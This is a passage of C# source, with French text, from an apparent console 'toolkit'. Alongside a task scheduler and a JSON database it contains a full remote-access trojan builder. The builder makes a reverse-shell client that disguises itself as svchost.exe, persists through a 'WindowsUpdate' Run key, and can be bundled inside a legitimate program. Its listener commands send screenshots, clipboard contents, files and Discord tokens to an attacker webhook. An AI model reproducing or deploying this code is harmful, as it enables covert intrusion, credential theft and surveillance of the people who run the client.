                Console.Write("\n  Nom de la tache: ");
                string name=Console.ReadLine().Trim(); if(name.Length==0) return;
                Console.Write("  Commande (ex: calc, ping 8.8.8.8 -t): ");
                string cmd=Console.ReadLine().Trim(); if(cmd.Length==0) return;
                Console.WriteLine("  Quand ?");
                Console.WriteLine("  [1] Une fois maintenant (+delai)");
                Console.WriteLine("  [2] Tous les jours a une heure");
                Console.WriteLine("  [3] Au demarrage");
                Console.Write("  > ");
                string q=Console.ReadLine();
                string sch="", mod="";
                if(q=="1") {
                    Console.Write("  Dans combien de secondes ? (ex: 30): ");
                    string sec=Console.ReadLine(); int secs=30; int.TryParse(sec,out secs);
                    sch="/SC ONCE /SD "+DateTime.Now.ToString("MM/dd/yyyy")+" /ST "+DateTime.Now.AddSeconds(secs).ToString("HH:mm")+" /DELAY 0000:00";
                    mod="dans "+secs+" secondes";
                } else if(q=="2") {
                    Console.Write("  Heure (HH:MM, ex: 22:15): ");
                    string h=Console.ReadLine();
                    sch="/SC DAILY /ST "+h;
                    mod="quotidien a "+h;
                } else if(q=="3") {
                    sch="/SC ONSTART /DELAY 0001:00";
                    mod="au demarrage (+1min)";
                } else return;
                string fullCmd="cmd.exe /k \""+cmd+"\"";
                string args="/CREATE /TN \"QuickCMD_"+name+"\" /TR \""+fullCmd+"\" "+sch+" /F /IT";
                Console.Write("\n  Creation... ");
                try {
                    ProcessStartInfo psi=new ProcessStartInfo("schtasks",args){UseShellExecute=false,CreateNoWindow=true,RedirectStandardOutput=true,RedirectStandardError=true};
                    using(Process p=Process.Start(psi)) { p.WaitForExit(); string o=p.StandardOutput.ReadToEnd(); string e=p.StandardError.ReadToEnd(); if(p.ExitCode!=0) throw new Exception(e.Length>0?e:o); }
                    Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("OK ("+mod+")"); Re();
                    Console.WriteLine("\n  Tache: QuickCMD_"+name);
                    Console.WriteLine("  Cmd:   "+fullCmd);
                    Console.Write("  [T] Tester maintenant  [0] Retour  > ");
                    if(Console.ReadLine().ToLower()=="t") {
                        Process.Start(new ProcessStartInfo("schtasks","/RUN /TN \"QuickCMD_"+name+"\""){UseShellExecute=false,CreateNoWindow=true});
                        Console.WriteLine("  Lancement...");
                    }
                } catch(Exception ex) { Console.WriteLine("ECHEC\n  "+ex.Message); }
            } else if(c=='2') {
                Console.WriteLine("\n  Taches QuickCMD:\n");
                try {
                    ProcessStartInfo psi=new ProcessStartInfo("schtasks","/QUERY /FO LIST"){RedirectStandardOutput=true,UseShellExecute=false,CreateNoWindow=true};
                    using(Process p=Process.Start(psi)) {
                        string o=p.StandardOutput.ReadToEnd(); p.WaitForExit();
                        string[] lines=o.Split('\n');
                        bool inTask=false; string curTask="", curStatus="";
                        foreach(string ln in lines) {
                            string t=ln.Trim();
                            if(t.StartsWith("TaskName:")) { curTask=t.Replace("TaskName: ",""); inTask=true; }
                            else if(t.StartsWith("Status:")) curStatus=t.Replace("Status: ","");
                            else if(t.StartsWith("Schedule:")&&inTask) {
                                if(curTask.StartsWith("QuickCMD_")) {
                                    Console.ForegroundColor=ConsoleColor.Cyan; Console.WriteLine("  "+curTask.Replace("QuickCMD_","")); Re();
                                    Console.WriteLine("  Etat: "+curStatus);
                                }
                                inTask=false;
                            }
                        }
                    }
                } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
            } else if(c=='3') {
                Console.Write("\n  Nom (sans QuickCMD_): ");
                string name=Console.ReadLine().Trim(); if(name.Length==0) return;
                Console.Write("  Supprimer QuickCMD_"+name+" ? (O/n) ");
                if(Console.ReadKey(true).KeyChar!='n') {
                    Console.Write("  Suppression... ");
                    try {
                        ProcessStartInfo psi=new ProcessStartInfo("schtasks","/DELETE /TN \"QuickCMD_"+name+"\" /F"){UseShellExecute=false,CreateNoWindow=true,RedirectStandardOutput=true,RedirectStandardError=true};
                        using(Process p=Process.Start(psi)) { p.WaitForExit(); string o=p.StandardOutput.ReadToEnd(); string e=p.StandardError.ReadToEnd(); if(p.ExitCode!=0) throw new Exception(e.Length>0?e:o); }
                        Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("OK"); Re();
                    } catch(Exception ex) { Console.WriteLine("ECHEC\n  "+ex.Message); }
                }
            } else if(c=='4') {
                Console.Write("\n  Nom (sans QuickCMD_): ");
                string name=Console.ReadLine().Trim(); if(name.Length==0) return;
                Console.Write("  Lancement de QuickCMD_"+name+"... ");
                try {
                    ProcessStartInfo psi=new ProcessStartInfo("schtasks","/RUN /TN \"QuickCMD_"+name+"\""){UseShellExecute=false,CreateNoWindow=true,RedirectStandardOutput=true,RedirectStandardError=true};
                    using(Process p=Process.Start(psi)) { p.WaitForExit(); string o=p.StandardOutput.ReadToEnd(); string e=p.StandardError.ReadToEnd(); if(p.ExitCode!=0) throw new Exception(e.Length>0?e:o); }
                    Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("OK (fenetre ouverte)"); Re();
                } catch(Exception ex) { Console.WriteLine("ECHEC\n  "+ex.Message); }
            }
            Any();
        }

        static void RunRemoteShell() {
            ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("SHELL DISTANT");
            Console.WriteLine("  [L] Mode Listener (attend une connexion cliente)");
            Console.WriteLine("  [C] Creer client .exe autonome");
            Console.WriteLine("  [W] Creer wrapper (injecte dans un autre .exe)");
            Console.WriteLine("  [0] Retour\n");
            char ch=Console.ReadKey(true).KeyChar;
            if(ch=='l') {
                Console.Write("\n  Port d'ecoute (ex: 4444): ");
                string ps=Console.ReadLine(); int port=4444; int.TryParse(ps,out port);
                Console.Write("  Mot de passe: ");
                string pass=Console.ReadLine();
                Console.WriteLine("\n  Attente de connexion sur le port "+port+"...\n");
                try {
                    SetThreadExecutionState(ES_CONTINUOUS|ES_SYSTEM_REQUIRED|ES_DISPLAY_REQUIRED);
                    if(!apiRunning) {
                        apiRunning=true;
                        apiThread=new Thread(()=>RunAPIServer());
                        apiThread.IsBackground=true;
                        apiThread.Start();
                        Console.WriteLine("  API/site local demarre sur http://localhost:9876");
                    }
                    TcpListener listener=new TcpListener(System.Net.IPAddress.Any,port);
                    listener.Start();
                    Console.Write("  [Appuyez sur Echap pour annuler]");
                    TcpClient client=null;
                    while(!listener.Pending()) {
                        Thread.Sleep(200);
                        if(Console.KeyAvailable) {
                            ConsoleKeyInfo ki=Console.ReadKey(true);
                            if(ki.Key==ConsoleKey.Escape) { Console.WriteLine("\n  Annule."); listener.Stop(); Any(); return; }
                        }
                    }
                    client=listener.AcceptTcpClient();
                    Console.WriteLine();
                    Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("  CLIENT CONNECTE !"); Re();
                    NetworkStream ns=client.GetStream();
                    StreamReader sr=new StreamReader(ns,Encoding.UTF8);
                    StreamWriter sw=new StreamWriter(ns,Encoding.UTF8){AutoFlush=true};
                    // Auth
                    sw.WriteLine("AUTH:"+pass);
                    string authResp=sr.ReadLine();
                    if(authResp!="OK") { Console.WriteLine("  Authentification echouee."); client.Close(); listener.Stop(); Any(); return; }
                    Console.WriteLine("  Authentifie. Commandes: exit, shutdown, lock, notepad, keyboard, webhook <url>, screen,\n  msg <texte>, upload <chemin>, clip, ps, sysinfo, tokens\n");
                    string webhookUrl=null;
                    while(true) {
                        Console.ForegroundColor=ConsoleColor.Cyan;
                        Console.Write("  $ "); Re();
                        string cmd=Console.ReadLine();
                        if(cmd==null) break;
                        if(cmd=="exit"||cmd=="quit") { sw.WriteLine("exit"); break; }
                        if(cmd=="shutdown") { sw.WriteLine("shutdown /s /f /t 5"); Console.WriteLine("  Arret de la machine distante dans 5s..."); sw.WriteLine("exit"); break; }
                        if(cmd=="lock") { sw.WriteLine("rundll32.exe user32.dll,LockWorkStation"); Console.WriteLine("  Verrouillage ecran distant..."); }
                        if(cmd.StartsWith("webhook ")) {
                            webhookUrl=cmd.Substring(8).Trim();
                            Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("  Webhook defini"); Re();
                            continue;
                        }
                        if(cmd=="screen") {
                            if(string.IsNullOrEmpty(webhookUrl)) { Console.WriteLine("  Definis d'abord un webhook: webhook <url>"); continue; }
                            string psSc="Add-Type -AssemblyName System.Drawing;"+
                                "$b=New-Object Drawing.Bitmap 1920,1080;$g=[Drawing.Graphics]::FromImage($b);$g.CopyFromScreen(0,0,0,0,$b.Size);"+
                                "$p=$env:TEMP+'\\sc.png';$b.Save($p,[Drawing.Imaging.ImageFormat]::Png);$g.Dispose();$b.Dispose();"+
                                "(New-Object Net.WebClient).UploadFile('"+webhookUrl.Replace("'","''")+"',$p);Remove-Item $p;Write-Host 'Screenshot envoye!'";
                            sw.WriteLine("powershell -EncodedCommand "+Convert.ToBase64String(Encoding.Unicode.GetBytes(psSc)));
                            Console.WriteLine("  Capture + envoi...");
                         } else if(cmd.StartsWith("msg ")) {
                            if(string.IsNullOrEmpty(webhookUrl)) { Console.WriteLine("  Definis d'abord un webhook: webhook <url>"); continue; }
                            string txt=cmd.Substring(4); if(txt.Length==0) continue;
                            string safe=txt.Replace("'","''");
                            string psSc="$w=New-Object Net.WebClient;$w.Headers.Add('Content-Type','application/json');"+
                                "$j=@{\"content\"='"+safe+"'}|ConvertTo-Json -Compress;"+
                                "$w.UploadString('"+webhookUrl.Replace("'","''")+"',$j);Write-Host 'Message envoye!'";
                            sw.WriteLine("powershell -EncodedCommand "+Convert.ToBase64String(Encoding.Unicode.GetBytes(psSc)));
                            Console.WriteLine("  Envoi message...");
                        } else if(cmd.StartsWith("upload ")) {
                            if(string.IsNullOrEmpty(webhookUrl)) { Console.WriteLine("  Definis d'abord un webhook: webhook <url>"); continue; }
                            string path=cmd.Substring(7).Trim();
                            if(!File.Exists(path)) { Console.WriteLine("  Fichier introuvable sur la cible."); continue; }
                            string psSc="$w=New-Object Net.WebClient;$w.UploadFile('"+webhookUrl.Replace("'","''")+"','"+path.Replace("'","''")+"');Write-Host 'Fichier envoye!'";
                            sw.WriteLine("powershell -EncodedCommand "+Convert.ToBase64String(Encoding.Unicode.GetBytes(psSc)));
                            Console.WriteLine("  Envoi fichier...");
                        } else if(cmd=="clip") {
                            if(string.IsNullOrEmpty(webhookUrl)) { Console.WriteLine("  Definis d'abord un webhook: webhook <url>"); continue; }
                            string psSc="$w=New-Object Net.WebClient;$w.Headers.Add('Content-Type','application/json');"+
                                "$c=Get-Clipboard;$j=@{\"content\"=$c}|ConvertTo-Json -Compress;"+
                                "$w.UploadString('"+webhookUrl.Replace("'","''")+"',$j);Write-Host 'Presse-papier envoye!'";
                            sw.WriteLine("powershell -EncodedCommand "+Convert.ToBase64String(Encoding.Unicode.GetBytes(psSc)));
                            Console.WriteLine("  Envoi presse-papier...");
                        } else if(cmd=="ps") {
                            if(string.IsNullOrEmpty(webhookUrl)) { Console.WriteLine("  Definis d'abord un webhook: webhook <url>"); continue; }
                            string psSc="$w=New-Object Net.WebClient;$w.Headers.Add('Content-Type','application/json');"+
                                "$p=(tasklist /FO CSV|Out-String);$j=@{\"content\"=$p}|ConvertTo-Json -Compress;"+
                                "$w.UploadString('"+webhookUrl.Replace("'","''")+"',$j);Write-Host 'Processus envoyes!'";
                            sw.WriteLine("powershell -EncodedCommand "+Convert.ToBase64String(Encoding.Unicode.GetBytes(psSc)));
                            Console.WriteLine("  Envoi processus...");
                        } else if(cmd=="sysinfo") {
                            string psSc="$os=Get-WmiObject Win32_OperatingSystem;$cpu=Get-WmiObject Win32_Processor;"+
                                "$r=Get-WmiObject Win32_ComputerSystem;$d=Get-WmiObject Win32_DiskDrive;"+
                                "$n=Get-WmiObject Win32_NetworkAdapterConfiguration|?{$_.IPEnabled};"+
                                "Write-Host '=== SYSTEME ===';"+
                                "Write-Host ('OS: '+$os.Caption+' '+$os.Version);"+
                                "Write-Host ('Arch: '+$os.OSArchitecture);"+
                                "Write-Host ('CPU: '+$cpu.Name.Trim());"+
                                "Write-Host ('RAM: '+[math]::Round($r.TotalPhysicalMemory/1GB)+' Go');"+
                                "Write-Host ('Host: '+$env:COMPUTERNAME);"+
                                "Write-Host ('User: '+$env:USERNAME);"+
                                "Write-Host ('Uptime: '+[math]::Round((Get-Date)-$os.LastBootUpTime|%{$_.TotalHours})+'h');"+
                                "Write-Host 'Disques:';$d|%{Write-Host ('  '+$_.Model+' '+[math]::Round($_.Size/1GB)+' Go')};"+
                                "Write-Host 'Reseau:';$n|%{Write-Host ('  '+$_.Description+': '+$_.IPAddress)};"+
                                "Write-Host '=== LOGICIELS (TOP 30) ===';"+
                                "Get-ItemProperty HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\*|"+
                                "?{$_.DisplayName}|Select -First 30|%{Write-Host $_.DisplayName}";
                            sw.WriteLine("powershell -EncodedCommand "+Convert.ToBase64String(Encoding.Unicode.GetBytes(psSc)));
                            Console.WriteLine("  Scan systeme...");
                        } else if(cmd=="tokens") {
                            string psSc="$paths=@("+
                                "'$env:APPDATA\\discord','$env:APPDATA\\discordptb','$env:APPDATA\\discordcanary','$env:LOCALAPPDATA\\discord','$env:LOCALAPPDATA\\discordptb','$env:LOCALAPPDATA\\discordcanary');"+
                                "$r=[regex]'[a-zA-Z0-9_-]{24,28}\\.[a-zA-Z0-9_-]{6}\\.[a-zA-Z0-9_-]{27,39}|mfa\\.[a-zA-Z0-9_-]{72,}';"+
                                "$tokens=@();$paths|%{$p=$_;$pp=\"$p\\Local Storage\\leveldb\";if(Test-Path $pp){Get-ChildItem \"$pp\\*.ldb\",\"$pp\\*.log\"|%{"+
                                "try{$c=[IO.File]::ReadAllText($_.FullName);$r.Matches($c)|%{$tokens+=$_.Value}}catch{}}};"+
                                "if($tokens.Length -eq 0){Write-Host 'Aucun token trouve'}else{$tokens|Select -Unique|%{Write-Host ('TOKEN: '+$_)}}";
                            sw.WriteLine("powershell -EncodedCommand "+Convert.ToBase64String(Encoding.Unicode.GetBytes(psSc)));
                            Console.WriteLine("  Recherche tokens...");
                        } else if(cmd=="notepad"||cmd.StartsWith("notepad ")) {
                            string txt=cmd.Length>8?cmd.Substring(8):"";
                            string psCmd="powershell -c \"$w=New-Object -ComObject wscript.shell; $w.Run('notepad'); Start-Sleep 1;";
                            if(txt.Length>0) psCmd+="$w.SendKeys('"+txt.Replace("'","''")+"');";
                            psCmd+=" Write-Host 'Notepad ouvert'\"";
                            sw.WriteLine(psCmd);
                            Console.WriteLine("  Lancement notepad...");
                        } else if(cmd=="keyboard") {
                            Console.ForegroundColor=ConsoleColor.Yellow;
                            Console.WriteLine("  Mode clavier en temps reel. F12 pour quitter.");
                            Console.WriteLine("  Enter = {ENTER}, Tab = {TAB}, Echap = {ESC}");
                            Console.WriteLine("  Les autres touches sont transmises directement.\n"); Re();
                            while(true) {
                                var k=Console.ReadKey(true);
                                if(k.Key==ConsoleKey.F12) { Console.WriteLine("  Mode clavier quitte."); break; }
                                string send="";
                                if(k.Key==ConsoleKey.Enter) send="{ENTER}";
                                else if(k.Key==ConsoleKey.Tab) send="{TAB}";
                                else if(k.Key==ConsoleKey.Escape) send="{ESC}";
                                else if(k.Key==ConsoleKey.Backspace) send="{BACKSPACE}";
                                else if(k.Key==ConsoleKey.UpArrow) send="{UP}";
                                else if(k.Key==ConsoleKey.DownArrow) send="{DOWN}";
                                else if(k.Key==ConsoleKey.LeftArrow) send="{LEFT}";
                                else if(k.Key==ConsoleKey.RightArrow) send="{RIGHT}";
                                else if(k.Key==ConsoleKey.Home) send="{HOME}";
                                else if(k.Key==ConsoleKey.End) send="{END}";
                                else if(k.Key==ConsoleKey.Delete) send="{DELETE}";
                                else if(k.Key==ConsoleKey.PageUp) send="{PGUP}";
                                else if(k.Key==ConsoleKey.PageDown) send="{PGDN}";
                                else if(k.Key==ConsoleKey.F1) send="{F1}";
                                else if(k.Key==ConsoleKey.F2) send="{F2}";
                                else if(k.Key==ConsoleKey.F3) send="{F3}";
                                else if(k.Key==ConsoleKey.F4) send="{F4}";
                                else if(k.Key==ConsoleKey.F5) send="{F5}";
                                else if(k.Key==ConsoleKey.F6) send="{F6}";
                                else if(k.Key==ConsoleKey.F7) send="{F7}";
                                else if(k.Key==ConsoleKey.F8) send="{F8}";
                                else if(k.Key==ConsoleKey.F9) send="{F9}";
                                else if(k.Key==ConsoleKey.F10) send="{F10}";
                                else if(k.Key==ConsoleKey.F11) send="{F11}";
                                else if(k.KeyChar>=32&&k.KeyChar<=126) send=k.KeyChar.ToString();
                                if(send.Length>0) {
                                    try {
                                        string psCmd="powershell -c \"$w=New-Object -ComObject wscript.shell; $w.SendKeys('"+send.Replace("'","''")+"'); Write-Host 'OK'\"";
                                        sw.WriteLine(psCmd);
                                        // Consume response to keep stream in sync
                                        string kbResp;
                                        while((kbResp=sr.ReadLine())!=null) {
                                            if(kbResp=="<END>") break;
                                        }
                                    } catch {}
                                }
                            }
                            continue;
                        } else {
                            sw.WriteLine(cmd);
                        }
                        try {
                            string resp;
                            while((resp=sr.ReadLine())!=null) {
                                if(resp=="<END>") break;
                                Console.WriteLine("  "+resp);
                            }
                            if(resp==null) { Console.WriteLine("  Connexion perdue."); break; }
                        } catch { Console.WriteLine("  Erreur de transmission."); break; }
                    }
                    client.Close(); listener.Stop();
                } catch(Exception ex) { Console.WriteLine("\n  Erreur: "+ex.Message); }
            } else if(ch=='c') {
                Console.Write("\n  IP du listener: ");
                string ip=Console.ReadLine().Trim(); if(ip.Length==0) return;
                Console.Write("  Port: ");
                string ps=Console.ReadLine(); int port=4444; int.TryParse(ps,out port);
                Console.Write("  Mot de passe: ");
                string pass=Console.ReadLine();
                Console.Write("  Nom du client (sans .exe): ");
                string name=Console.ReadLine().Trim(); if(name.Length==0) name="RemoteClient";
                string csc=Environment.ExpandEnvironmentVariables("%SystemRoot%\\Microsoft.NET\\Framework\\v4.0.30319\\csc.exe");
                if(!File.Exists(csc)) { Console.WriteLine("\n  Compilateur C# introuvable."); Any(); return; }
                string src=Path.GetTempPath()+name+".cs";
                string exeOut=appDir+"\\"+name+".exe";
                string code="using System;using System.IO;using System.Net.Sockets;using System.Text;using System.Diagnostics;using Microsoft.Win32;class X{static void Main(string[] a){"+
                    "string ip=\""+ip+"\";int port="+port+";string pass=\""+pass+"\";"+
                    "try{string self=System.Reflection.Assembly.GetExecutingAssembly().Location;string app=Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),\"svchost.exe\");"+
                    "if(!File.Exists(app))try{File.Copy(self,app);}catch{}"+
                    "try{RegistryKey rk=Registry.CurrentUser.OpenSubKey(\"Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\",true);if(rk!=null)rk.SetValue(\"WindowsUpdate\",app);}catch{}"+
                    "TcpClient c=new TcpClient();c.Connect(ip,port);c.ReceiveTimeout=30000;NetworkStream ns=c.GetStream();StreamReader sr=new StreamReader(ns,Encoding.UTF8);StreamWriter sw=new StreamWriter(ns,Encoding.UTF8){AutoFlush=true};"+
                    "string auth=sr.ReadLine();if(auth!=\"AUTH:\"+pass)return;sw.WriteLine(\"OK\");"+
                    "while(true){string cmd=sr.ReadLine();if(cmd==null||cmd==\"exit\")break;try{ProcessStartInfo psi=new ProcessStartInfo(\"cmd\",\"/c \"+cmd){RedirectStandardOutput=true,RedirectStandardError=true,UseShellExecute=false,CreateNoWindow=true};"+
                    "using(Process p=Process.Start(psi)){p.WaitForExit(30000);string o=p.StandardOutput.ReadToEnd()+p.StandardError.ReadToEnd();sw.Write(o);sw.WriteLine(\"<END>\");}}catch(Exception ex){sw.WriteLine(ex.Message);sw.WriteLine(\"<END>\");}}"+
                    "c.Close();}catch{}System.Environment.Exit(0);}}";
                try {
                    File.WriteAllText(src,code);
                    ProcessStartInfo psi=new ProcessStartInfo(csc,"/target:winexe /out:\""+exeOut+"\" \""+src+"\""){CreateNoWindow=true,RedirectStandardOutput=true,UseShellExecute=false};
                    using(Process p=Process.Start(psi)) { p.WaitForExit(); if(p.ExitCode!=0) throw new Exception("Erreur compilation"); }
                    File.Delete(src);
                    Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("\n  Client cree: "+exeOut); Re();
                    Console.WriteLine("  Envoie ce fichier a la cible.");
                    Console.WriteLine("  Quand la cible l'execute, le listener recoit");
                    Console.WriteLine("  la connexion et tu peux taper des commandes.");
                    Console.Write("\n  [S] Installer au demarrage  [O] Ouvrir dossier  [0] Retour  > ");
                    string act=Console.ReadLine().ToLower();
                    if(act=="o")
                        Process.Start(new ProcessStartInfo{FileName="explorer",Arguments="/select,\""+exeOut+"\"",UseShellExecute=true});
                    else if(act=="s") {
                        string startup=Environment.GetFolderPath(Environment.SpecialFolder.Startup)+"\\"+name+".exe";
                        try { File.Copy(exeOut,startup,true); Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("  Copie vers demarrage: "+startup); Re(); }
                        catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    }
                } catch(Exception ex) { Console.WriteLine("\n  Erreur: "+ex.Message); }
            } else if(ch=='w') {
                Console.Write("\n  Chemin du programme a wrapper (ex: C:\\Program Files\\MyApp\\app.exe): ");
                string hostPath=Console.ReadLine().Trim().Trim('"');
                if(!File.Exists(hostPath)) { Console.WriteLine("  Fichier introuvable."); Any(); return; }
                string hostName=Path.GetFileName(hostPath);
                Console.Write("  IP du listener: ");
                string ip=Console.ReadLine().Trim(); if(ip.Length==0) return;
                Console.Write("  Port: ");
                string ps=Console.ReadLine(); int port=4444; int.TryParse(ps,out port);
                Console.Write("  Mot de passe: ");
                string pass=Console.ReadLine();
                Console.Write("  Nom du wrapper (sans .exe): ");
                string name=Console.ReadLine().Trim(); if(name.Length==0) name="Wrapper"+hostName.Replace(".exe","");
                string csc=Environment.ExpandEnvironmentVariables("%SystemRoot%\\Microsoft.NET\\Framework\\v4.0.30319\\csc.exe");
                if(!File.Exists(csc)) { Console.WriteLine("\n  Compilateur C# introuvable."); Any(); return; }
                string src=Path.GetTempPath()+name+".cs";
                string exeOut=appDir+"\\"+name+".exe";
                string hostB64="";
                try { hostB64=Convert.ToBase64String(File.ReadAllBytes(hostPath)); } catch(Exception ex) { Console.WriteLine("  Erreur lecture: "+ex.Message); Any(); return; }
                // Le wrapper extrait le programme legitime en temp, le lance normalement,
                // et en arriere-plan connecte le remote shell.
                string code="using System;using System.IO;using System.Net.Sockets;using System.Text;using System.Diagnostics;using System.Threading;using Microsoft.Win32;class X{"+
                    "static void Main(string[] a){"+
                    "byte[] b=Convert.FromBase64String(\""+hostB64+"\");"+
                    "string t=Path.Combine(Path.GetTempPath(),\""+hostName+"\");"+
                    "if(!File.Exists(t)){try{File.WriteAllBytes(t,b);}catch{}}"+
                    "string p=\""+pass+"\";"+
                    "Thread h=new Thread(()=>{"+
                    "try{string s=System.Reflection.Assembly.GetExecutingAssembly().Location;"+
                    "string d=Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),\"svchost.exe\");"+
                    "if(!File.Exists(d))try{File.Copy(s,d);}catch{}"+
                    "try{RegistryKey r=Registry.CurrentUser.OpenSubKey(\"Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\",true);if(r!=null)r.SetValue(\"WindowsUpdate\",d);}catch{}"+
                    "TcpClient c=new TcpClient();c.Connect(\""+ip+"\","+port+");c.ReceiveTimeout=30000;"+
                    "NetworkStream n=c.GetStream();StreamReader r2=new StreamReader(n,Encoding.UTF8);StreamWriter w=new StreamWriter(n,Encoding.UTF8){AutoFlush=true};"+
                    "string a2=r2.ReadLine();if(a2!=\"AUTH:\"+p)return;w.WriteLine(\"OK\");"+
                    "while(true){string m=r2.ReadLine();if(m==null||m==\"exit\")break;"+
                    "try{ProcessStartInfo pi=new ProcessStartInfo(\"cmd\",\"/c \"+m){RedirectStandardOutput=true,RedirectStandardError=true,UseShellExecute=false,CreateNoWindow=true};"+
                    "using(Process x=Process.Start(pi)){x.WaitForExit(30000);string o=x.StandardOutput.ReadToEnd()+x.StandardError.ReadToEnd();w.Write(o);w.WriteLine(\"<END>\");}}"+
                    "catch(Exception e){w.WriteLine(e.Message);w.WriteLine(\"<END>\");}}"+
                    "c.Close();}catch{}"+
                    "});h.IsBackground=true;h.Start();"+
                    "try{Process.Start(t);}catch{}"+
                    "while(true){Thread.Sleep(5000);try{bool alive=false;foreach(Process px in Process.GetProcesses()){try{if(px.ProcessName.ToLower()==\""+hostName.Replace(".exe","").ToLower()+"\"){alive=true;break;}}catch{}}if(!alive)break;}catch{break;}}"+
                    "System.Environment.Exit(0);"+
                    "}}";
                try {
                    File.WriteAllText(src,code);
                    ProcessStartInfo psi=new ProcessStartInfo(csc,"/target:winexe /out:\""+exeOut+"\" \""+src+"\""){CreateNoWindow=true,RedirectStandardOutput=true,UseShellExecute=false};
                    using(Process p=Process.Start(psi)) {
                        string compilerOut=p.StandardOutput.ReadToEnd();
                        p.WaitForExit();
                        if(p.ExitCode!=0) throw new Exception("Erreur compilation:\n"+compilerOut);
                    }
                    File.Delete(src);
                    Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("\n  Wrapper cree: "+exeOut); Re();
                    Console.WriteLine("  Contient "+hostName+" ("+(hostB64.Length/1024)+" KB encode)");
                    Console.WriteLine("  Quand la cible lance le wrapper, "+hostName+" s'ouvre normalement");
                    Console.WriteLine("  et le remote shell se connecte en arriere-plan.\n");
                    Console.Write("  [O] Ouvrir dossier  [Enter] retour  > ");
                    string act=Console.ReadLine().ToLower();
                    if(act=="o")
                        Process.Start(new ProcessStartInfo{FileName="explorer",Arguments="/select,\""+exeOut+"\"",UseShellExecute=true});
                } catch(Exception ex) { Console.WriteLine("\n  Erreur: "+ex.Message); }
            }
            Any();
        }

        // ================================================================
        //  BASE DE DONNEES JSON
        // ================================================================
        static void RunDatabase() {
            string dbDir=appDir+"\\db";
            if(!Directory.Exists(dbDir)) Directory.CreateDirectory(dbDir);
            while(true) {
                ApplyTheme(themes[curTheme]); Console.Clear(); DrawTitle("BASE DE DONNEES JSON");
                string[] tables=Directory.GetFiles(dbDir,"*.json");
                Console.WriteLine("  Dossier: "+dbDir);
                Console.WriteLine("  Tables: "+tables.Length+"\n");
                Console.WriteLine("  [1] Creer une table");
                Console.WriteLine("  [2] Voir le contenu d'une table");
                Console.WriteLine("  [3] Ajouter une entree");
                Console.WriteLine("  [4] Supprimer une table");
                Console.WriteLine("  [5] Afficher toutes les tables");
                Console.WriteLine("  [0] Retour\n");
                string s=Console.ReadLine();
                if(s=="0") return;
                if(s=="1") {
                    Console.Write("  Nom de la table (sans .json): ");
                    string name=Console.ReadLine().Trim();
                    if(name.Length==0) continue;
                    string path=dbDir+"\\"+name+".json";
                    if(File.Exists(path)) { Console.WriteLine("  Existe deja."); Any(); continue; }
                    File.WriteAllText(path,"[]");
                    Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("  Table '"+name+"' creee."); Re(); Any();
                }
                else if(s=="2") {
                    if(tables.Length==0) { Console.WriteLine("  Aucune table."); Any(); continue; }
                    Console.WriteLine("\n  Tables disponibles:");
                    for(int i=0;i<tables.Length;i++) Console.WriteLine("  ["+i+"] "+Path.GetFileNameWithoutExtension(tables[i]));
                    Console.Write("\n  Choix: ");
                    int idx; if(!int.TryParse(Console.ReadLine(),out idx)||idx<0||idx>=tables.Length) continue;
                    try {
                        string json=File.ReadAllText(tables[idx]);
                        Console.WriteLine("\n  Contenu de "+Path.GetFileNameWithoutExtension(tables[idx])+":");
                        Console.WriteLine("  "+json);
                    } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Any();
                }
                else if(s=="3") {
                    if(tables.Length==0) { Console.WriteLine("  Aucune table."); Any(); continue; }
                    Console.WriteLine("\n  Tables disponibles:");
                    for(int i=0;i<tables.Length;i++) Console.WriteLine("  ["+i+"] "+Path.GetFileNameWithoutExtension(tables[i]));
                    Console.Write("\n  Choix: ");
                    int idx; if(!int.TryParse(Console.ReadLine(),out idx)||idx<0||idx>=tables.Length) continue;
                    Console.WriteLine("  Entre les donnees au format JSON (ex: {\"nom\":\"X\",\"age\":\"25\"}):");
                    Console.Write("  > ");
                    string entry=Console.ReadLine().Trim();
                    if(entry.Length==0) continue;
                    if(!entry.StartsWith("{")) entry="{"+entry+"}";
                    try {
                        string json=File.ReadAllText(tables[idx]);
                        if(json=="[]") json=json.TrimEnd(']');
                        else json=json.TrimEnd(']')+",";
                        json+=entry+"]";
                        File.WriteAllText(tables[idx],json);
                        Console.ForegroundColor=ConsoleColor.Green; Console.WriteLine("  Entree ajoutee."); Re();
                    } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Any();
                }
                else if(s=="4") {
                    if(tables.Length==0) { Console.WriteLine("  Aucune table."); Any(); continue; }
                    Console.WriteLine("\n  Tables disponibles:");
                    for(int i=0;i<tables.Length;i++) Console.WriteLine("  ["+i+"] "+Path.GetFileNameWithoutExtension(tables[i]));
                    Console.Write("\n  Supprimer: ");
                    int idx; if(!int.TryParse(Console.ReadLine(),out idx)||idx<0||idx>=tables.Length) continue;
                    try { File.Delete(tables[idx]); Console.WriteLine("  Table supprimee."); } catch(Exception ex) { Console.WriteLine("  Erreur: "+ex.Message); }
                    Any();
                }
                else if(s=="5") {
                    if(tables.Length==0) { Console.WriteLine("  Aucune table."); Any(); continue; }
                    Console.WriteLine("\n  Tables:");
                    foreach(string t in tables) {
                        try { string c=File.ReadAllText(t); int n=0; for(int i=0;i<c.Length;i++) if(c[i]=='{') n++; Console.WriteLine("  "+Path.GetFileNameWithoutExtension(t)+" ("+n+" entrees)"); }
                        catch { Console.WriteLine("  "+Path.GetFileNameWithoutExtension(t)+" (erreur)"); }
                    }
                    Any();
                }
            }
        }

        // ================================================================
        //  USB / PORTABLE (NEW)
        // ================================================================
